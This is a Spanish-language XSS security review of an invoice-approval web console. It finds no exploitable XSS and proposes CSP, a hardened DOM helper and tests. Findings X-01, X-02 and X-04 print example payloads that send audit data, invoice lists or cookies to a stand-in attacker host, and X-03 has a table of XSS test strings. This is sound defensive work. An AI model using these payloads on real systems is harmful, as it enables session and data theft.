# 26 · XSS en la consola de aprobación (`wires-console`)

**Fecha:** 14 dic 2026 · **Alcance:** `apps/wires-console` (`public/index.html`, `src/server.ts`, `src/api.ts`, `src/http-utils.ts`, `src/seed.ts`) · **Modo:** solo lectura (no se ejecutó el servidor ni un navegador; no se instaló nada).

## Veredicto corto

**No se encontró un XSS explotable en la consola al corte.** El frontend construye todo el DOM con `createElement`, `textContent` y `createTextNode`; no hay un solo `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval` ni `new Function` en el repo (grep). Los datos hostiles del XML, del agente y del actor terminan en nodos de texto o en valores de atributo puestos con `setAttribute`, que no se interpretan como HTML.

Lo que sí falta es defensa en profundidad: **no hay CSP**, el helper `el()` es un sink latente que aceptaría `href: javascript:` o un `on*` en string si un futuro call site le pasa datos, no hay ninguna prueba de frontend que fije el escaping, y el texto hostil (actor, justificación, explicación, motivo) **queda persistido sin neutralizar** esperando la futura vista de auditoría "¿Por qué?".

## Contexto: superficies y flujo del dato

La consola es una sola página estática servida por `server.ts:27-37`, con un `<style>` (líneas 9-752) y un `<script>` inline (804-1997) en `public/index.html`. El servidor solo enruta `/`, `/index.html`, `GET /api/documents`, `GET /api/audit`, `POST /api/proposals/:id/decision` y `POST /api/proposals/:id/edit` (`server.ts:39-66`).

```text
XML no confiable (Gmail/adjunto)
  └─ safe-parse → ParsedInvoice (nombre emisor/receptor ≤ 300 chars, Zod sin filtro de caracteres)
       └─ reglas R1..R8 (detalle puede citar contenido del XML)
            └─ propuesta (motivo, explicación, cuenta)  ──┐
actor / justificación (humano, texto libre) ──┐           │
                                             ▼           ▼
                         approval-gate + audit en memoria
                                             │
                                             ▼
                    JSON (/api/documents, /api/audit) → index.html
                                             │
                                             ▼
                    el(...) → textContent / setAttribute / value
```

Nada de ese camino llega a un parser de HTML. Los campos que se pintan son: `emisor`, `receptor`, `clave`, `total`, `moneda`, `fechaEmision`, `deadlineAt`, `diasHabilesRestantes`, `estado`, `reglas[].regla`, `reglas[].detalle`, `propuesta.action`, `version`, `cuentaContable`, `motivo`, `explicacionAgente`, `contentHash`, `aprobada` (`api.ts:8-31`, `49-79`).

### Modelo de amenaza que aplica (y el que no)

El "solo loopback" (`http-utils.ts:48-89`, con chequeo de `Host` y `Origin`) no reduce el riesgo de XSS: el atacante no necesita hablarle a la consola. Manda una factura por correo con el payload en `<Emisor><Nombre>`, o convence a la persona de aprobar una propuesta con un `actor`/justificación hostiles; el navegador de la víctima ejecuta lo que haya que ejecutar cuando la persona abre la consola. El XSS, si aparece, hereda toda la autoridad de la sesión humana: la consola no tiene autenticación (S1 de `docs/wires/seguridad.md:107`), así que puede leer todas las facturas del tenant y hacer clic en "Aprobar" con cualquier `actor`.

## Hallazgos

| ID | Severidad | Título | ¿Explotable hoy? |
| --- | --- | --- | --- |
| X-01 | Media (hardening) | Consola sin CSP ni cabeceras defensivas | No por sí solo: multiplica cualquier sink futuro |
| X-02 | Media (latente) | `el()` acepta atributos arbitrarios: `on*` en string y URLs sin validar | No: hoy ningún call site le pasa datos a un atributo peligroso |
| X-03 | Baja | Sin pruebas de frontend que fijen el escaping | No: es ausencia de test, no de control |
| X-04 | Baja (futura) | Texto hostil persistido y ya servido por `/api/audit`; la vista "¿Por qué?" será el próximo sink | No: la UI actual no consume `/api/audit` |
| X-05 | Info | Falta `X-Content-Type-Options: nosniff`; el 404 refleja `pathname` en JSON | No: la reflexión sale percent-encoded y en `application/json` |

---

### X-01 · Sin CSP: cualquier sink futuro ejecuta con la autoridad de la consola

**Evidencia.** El HTML se sirve con una única cabecera, `content-type` (`server.ts:30`). No hay `Content-Security-Policy` en el servidor ni un `<meta http-equiv>` en el `<head>` (`index.html:3-8`). Hay un script inline (`index.html:804-1997`) y un bloque de estilos inline (`9-752`), que son justamente lo que una CSP estricta tiene que permitir explícitamente. Tampoco hay `frame-ancestors` (clickjacking de la compuerta) ni `Referrer-Policy`.

**Payload concreto.** El que la CSP debe neutralizar si mañana aparece un sink:

```html
<img src=x onerror="fetch('/api/audit').then(r=>r.text()).then(t=>fetch('https://atacante.example/?d='+encodeURIComponent(t)))">
<svg onload="fetch('/api/documents').then(r=>r.json()).then(d=>fetch('https://atacante.example/?d='+encodeURIComponent(JSON.stringify(d))))"></svg>
```

Con la página sin CSP, cualquiera de esos dos se ejecuta en cuanto se inserte como markup. También permite exfiltrar la bandeja completa (clave, emisor, receptor) o hacer `fetch` de una decisión.

**Mitigación propuesta.** Cabecera en `server.ts` (no `<meta>`, porque `frame-ancestors` se ignora en meta):

```text
Content-Security-Policy:
  default-src 'self';
  script-src 'sha256-waKUnSweBhyz9uqexUTL/5yBHWXSledlkN8UahSInM4=';
  script-src-attr 'none';
  style-src 'sha256-GYx5VOUpE1yyQWd/kBeIRyTlJSGyp6H1SjRESV2aEuc=';
  img-src 'self' data:;
  connect-src 'self';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  form-action 'self'
```

Los dos hashes son del contenido exacto al corte (calculados con `sha256` sobre el texto entre `<script>…</script>` y `<style>…</style>`); se invalidan con cualquier edición, así que lo sostenible es mover el script y el CSS a archivos servidos por la consola y usar `script-src 'self'; style-src 'self'`. `img-src data:` hace falta por el favicon inline (`index.html:8`). Sumar `X-Content-Type-Options: nosniff` y `Referrer-Policy: no-referrer` en todas las respuestas. Opcional (Chromium): `require-trusted-types-for 'script'; trusted-types 'none'`.

---

### X-02 · `el()` es un sink latente: atributos arbitrarios, `on*` en string y URLs sin validar

**Evidencia.** `index.html:1023-1041`:

```js
else if (key.startsWith("on") && typeof value === "function") node.addEventListener(...);
else if (value === true) node.setAttribute(key, "");
else node.setAttribute(key, String(value));
```

- Un `on*` que **no** sea función cae en `setAttribute("onclick", "<código>")` → manejador inline ejecutable.
- Cualquier atributo URL (`href`, `src`, `formaction`, `xlink:href`, `srcdoc`) se escribe tal cual, sin validar el esquema.
- No hay allowlist de nombres de atributo: el helper acepta lo que le pasen.

Hoy los call sites son disciplinados: los únicos atributos que reciben datos son `title` (nombre del emisor en `1157`, hash en `1445`), `dataset.docId` (`1151`) y `value` de inputs/textarea (`1532`, `1635`, `1646`), y todos son inertes. No hay `href`, `src` ni `on*` alimentados por datos (grep de `.href`, `.src`, `location` en `index.html`: cero coincidencias fuera de `setTimeout`). Los `id`, `name` y clases son literales o derivados de valores fijos (`estadoChip` 928-936, `actionChip` 938-945, `plazoBadge` 979-987), así que tampoco hay DOM clobbering hoy.

**Payloads concretos (call sites futuros).**

```js
// 1. URL con esquema peligroso
el("a", { href: doc.enlace }, "Ver comprobante")
// doc.enlace = "javascript:fetch('//atacante.example/'+document.cookie)"

// 2. Manejador inline pasado como string
el("span", { onmouseover: doc.motivo }, "detalle")
// doc.motivo = "alert(document.domain)"

// 3. HTML crudo en un iframe
el("iframe", { srcdoc: prop.explicacionAgente })
// prop.explicacionAgente = "<script>alert(1)</script>"
```

**Mitigación propuesta.** Endurecer `el()`:

```js
const URL_ATTRS = new Set(["href", "src", "formaction", "xlink:href"]);
const ALLOWED = new Set(["class","id","title","type","name","value","for","role",
  "tabindex","hidden","disabled","required","novalidate","autocomplete","maxlength",
  "minlength","aria-*","data-*","href","src"]);
for (const [key, value] of Object.entries(attrs)) {
  if (/^on/i.test(key)) {
    if (typeof value !== "function") throw new Error("ERR_UNSAFE_ATTR " + key);
    node.addEventListener(key.slice(2).toLowerCase(), value);
    continue;
  }
  if (key === "srcdoc" || key === "innerHTML") throw new Error("ERR_UNSAFE_ATTR " + key);
  if (URL_ATTRS.has(key) && !/^(https?:|mailto:|\/|\.\/|\.\.\/|#)/i.test(String(value)))
    throw new Error("ERR_UNSAFE_URL");
  ...
}
```

Y regla de estilo: para URLs externas usar un helper `safeLink()` que solo acepte `http:`/`https:`; para texto enriquecido, no usar HTML: si el agente necesita formato, sanitizar con una allowlist (por ejemplo DOMPurify) o renderizar Markdown a nodos.

---

### X-03 · Sin pruebas de frontend: el escaping es correcto pero no está fijado

**Evidencia.** `apps/wires-console/tests/api.test.ts` es lo único que existe y prueba solo `api.ts` (5 casos). `vitest.config.ts:3-12` no configura entorno DOM. No hay test que monte `index.html` ni que verifique que un campo hostil siga siendo texto. La revisión previa ya lo anotó (`reports/wave-02/03-review-apps.md:261-267`, H14) y sigue igual.

**Set de payloads concreto (un campo por vez).**

| Campo pintado | Payload | Dónde se pinta |
| --- | --- | --- |
| `emisor` / `receptor` | `<img src=x onerror=alert(1)>` | título del detalle `1316`, bandeja `1157` |
| `clave` | `'"><svg onload=alert(1)>` | `1331` |
| `reglas[].regla` | `<script>alert(1)</script>` | `1376`, `1386` |
| `reglas[].detalle` | `<iframe srcdoc="<script>alert(1)</script>">` | `1387` |
| `propuesta.motivo` | `<a href="javascript:alert(1)">x</a>` | `1428` |
| `explicacionAgente` | `<svg/onload=alert(document.domain)>` | `1437` |
| `cuentaContable` | `<img src=x onerror=alert(1)>` | `1427`, `1635` |
| `estado` | `<img src=x onerror=alert(1)>` | `936`, `1164` |
| `moneda` | `"><img src=x onerror=alert(1)>` | `1158`, `1339` |
| `actor` | `" autofocus onfocus="alert(1)` | `1532` (valor inicial) |
| `justificación` | `<svg onload=alert(1)>` | se guarda en auditoría (`api.ts:135`) |

**Resultado esperado hoy:** todos se ven como texto literal. **Test propuesto:** montar el HTML en jsdom (o Playwright) con un DTO sembrado con esos payloads y afirmar `textContent` igual al payload y `container.querySelectorAll("img,script,iframe,svg,a[href^='javascript:'],*[onerror],*[onload]").length === 0` (el `<svg>` estático del header es el único preexistente). Además, un test unitario de `el()` que espere excepción para `{ onerror: "alert(1)" }`, `{ href: "javascript:alert(1)" }` y `{ srcdoc: "<b>x</b>" }`.

**Mitigación propuesta.** Ese test + una regla de lint/CI que falle si aparece `innerHTML|outerHTML|insertAdjacentHTML|document.write|eval|new Function` bajo `apps/wires-console`.

---

### X-04 · Texto hostil persistido: actor, justificación, explicación y motivo esperan la vista de auditoría

**Evidencia.** `decide()` guarda `actor` y `justificacion` **crudos** en el evento de auditoría (`api.ts:125-137`); `edit()` guarda el `contentHash` y metadatos (`166-178`). `redactAuditText` no se llama en ningún escritor (grep: solo definición y test), y aunque se llamara, su regex (`packages/core/src/redact.ts:7-27`) tapa PII y secretos, **no** escapa `<`, `>` ni comillas. `GET /api/audit` ya devuelve esos eventos (`server.ts:44-50`); la UI actual no los consume, pero el spec pide la vista "¿Por qué?" por factura, y ahí actor/justificación/explicación se van a pintar. Lo mismo aplica a `propuesta.motivo`, `explicacionAgente` y `cuentaContable`, que se persisten en la propuesta.

**Payload concreto (stored).**

1. Aprobar una propuesta con `actor = <img src=x onerror=alert(1)>` y `justificacion = <svg onload=fetch('//atacante.example/?c='+document.cookie)>`.
2. Cuando exista la vista "¿Por qué?" y use `innerHTML` (o un renderer de Markdown sin sanitizar) para mostrar la cadena de eventos: `row.innerHTML = \`<b>${event.actorId}</b>: ${event.payloadRedactado.justificacion}\`` → el payload ejecuta dentro de la consola.

Hoy el único lugar donde el actor se repinta es el `value` del input (`index.html:1532`), que es propiedad, no markup. Por eso es "futura", no explotable.

**Mitigación propuesta.** Regla dura para la vista de auditoría: `textContent` nodo por nodo (o `el()` con hijos de texto), nunca `innerHTML`; si se quiere resaltar, construir con `createElement`. Mantener el dato fiel en la auditoría (no "limpiarlo" al guardar, porque es evidencia), y neutralizar solo al mostrar. Si el agente necesita negrita o listas, sanitizar el Markdown resultante con allowlist o renderizar a nodos. Sumar CSP de X-01 y, cuando esté, Trusted Types: así un `innerHTML` futuro lanza en vez de ejecutar.

---

### X-05 · Sin `nosniff`; el 404 refleja el `pathname` en JSON

**Evidencia.** `sendJson` (`http-utils.ts:16-27`) no manda `X-Content-Type-Options`; el HTML tampoco (`server.ts:30`). El 404 responde `{ error: "ERR_NOT_FOUND", path: url.pathname }` (`server.ts:66`), y el 500 responde `err.message` (`server.ts:71-75`), que puede incluir texto del input.

**Payload concreto.**

```text
GET /api/%3Csvg%20onload=alert(1)%3E
→ 200/404 application/json: {"error":"ERR_NOT_FOUND","path":"/api/%3Csvg%20onload=alert(1)%3E"}
```

`url.pathname` conserva el percent-encoding (verificado: `new URL('/<img src=x onerror=alert(1)>', ...).pathname` devuelve `/%3Cimg%20src=x%20onerror=alert(1)%3E`), así que el `<` no se refleja crudo y en un navegador moderno el `application/json` no se interpreta como HTML. El riesgo es residual (navegadores viejos que hacen sniffing); igual el control correcto es `nosniff` y no reflejar la ruta.

**Mitigación propuesta.** `X-Content-Type-Options: nosniff` en todas las respuestas; devolver `{ error: "ERR_NOT_FOUND" }` sin `path` (o escaparlo). Mantener `content-type: application/json; charset=utf-8`.

## Lo que se verificó como correcto (evidencia)

- **Cero sinks de HTML:** grep de `innerHTML|outerHTML|insertAdjacentHTML|document.write|srcdoc|dangerouslySetInnerHTML|createContextualFragment|DOMParser` en todo el repo: sin coincidencias en código.
- **Texto siempre como texto:** `el()` usa `node.textContent = value` para `text` (`index.html:1028`) y `document.createTextNode(String(child))` para los hijos (`1038`); `announce` usa `textContent` (`1045`); los errores y banners pasan por `textContent` (`1466`, `1472`, `1477`, `1484`, `1493`).
- **Atributos con datos, inertes:** `title` (1157, 1445), `dataset.docId` (1151), `value` (1532, 1635, 1646) y las comparaciones de `dataset` (1234) no son sinks.
- **Sin URLs dinámicas:** `decisionUrl`/`editUrl` usan `encodeURIComponent` (`811-812`); `fetch` solo apunta a rutas relativas fijas (1819, 1913, 1960). No hay asignaciones a `location`, `href`, `src` ni `window.open`.
- **Sin IDs/clases controlados por datos:** todos los `id`/`name` son literales (grep de `id:` en `index.html`); las clases se arman con strings fijos. No hay DOM clobbering.
- **El HTML no refleja entrada:** `GET /` devuelve siempre el mismo archivo; la query no se interpola. El único eco está en el JSON del 404 (X-05).
- **Sin dependencias de terceros en el frontend:** no hay `<script src>` ni CDNs, así que no hay XSS por supply chain en la página.
- **Frontera de red:** loopback + `Host` + `Origin` (`http-utils.ts:64-89`) reduce rebinding/CSRF, pero (repetido a propósito) no es un control anti-XSS porque el dato hostil entra por el XML y por el texto que la persona escribe.

## Riesgos

1. **El XSS en la consola vale más que "un alert".** La consola muestra todas las facturas pendientes (`clave`, `emisor`, `receptor`, montos) y puede aprobar o editar propuestas. Un XSS ahí puede aprobar una factura fraudulenta con `actor` arbitrario y justificación arbitraria; la compuerta la registraría como decisión humana. Aunque la consola sea local, el impacto es de negocio (Mensaje Receptor con efecto legal).
2. **La deuda se paga cuando se agregue la vista de auditoría.** Es el lugar natural para `innerHTML` (se quiere ver la cadena "bonita"), y ya tiene texto hostil almacenado esperando.
3. **Sin CSP, cualquier regresión futura es un XSS completo.** El código de hoy es cuidadoso; la CSP es lo que hace que un descuido de mañana sea un error bloqueado y no una ejecución.
4. **El modelo de amenaza no menciona XSS.** `docs/wires/seguridad.md` cubre XXE, prompt injection, aprobación y secretos, pero no la consola como superficie de ejecución de script. Conviene agregar T13 (XSS en la consola) con sus mitigaciones (CSP, textContent, Trusted Types).

## Propuestas priorizadas

- **P0 (antes de mostrar la consola a una pyme):** CSP + `nosniff` (X-01), endurecer `el()` (X-02) y la regla "auditoría se pinta con `textContent`" (X-04).
- **P1:** test DOM con el set de payloads de X-03 y regla de lint que prohíba sinks de HTML; documentar el XSS en el modelo de amenaza.
- **P2:** Trusted Types, mover el script/estilo a archivos externos (CSP sin hashes frágiles), helper `safeLink()` y revisión obligatoria de cualquier renderer de Markdown que se agregue.

## Qué no verifiqué

- **No ejecuté** el servidor ni un navegador: ningún payload se probó en runtime; los veredictos salen de leer el código y del modelo del DOM, no de una sonda dinámica.
- **No corrí la suite de pruebas** (`pnpm test`) ni un typecheck.
- **No probé la CSP propuesta** en un navegador; los hashes son del contenido actual y se regeneran con cualquier edición (no son una recomendación estable, son una demostración de que la CSP con hash es posible sin `'unsafe-inline'`).
- **No verifiqué soporte** de Trusted Types por navegador/versión (es un "por verificar", no un hecho).
- **No revisé** las dependencias del workspace ni un despliegue/proxy inverso que pudiera agregar cabeceras (no hay en el repo).
- **No revisé los artefactos de UiPath ni Power Automate** como superficie de XSS: no son HTML de la consola (Power Automate Desktop tiene su propio runtime; queda fuera de este alcance).
- **No toqué git ni el resto del repo:** este informe es el único archivo escrito.
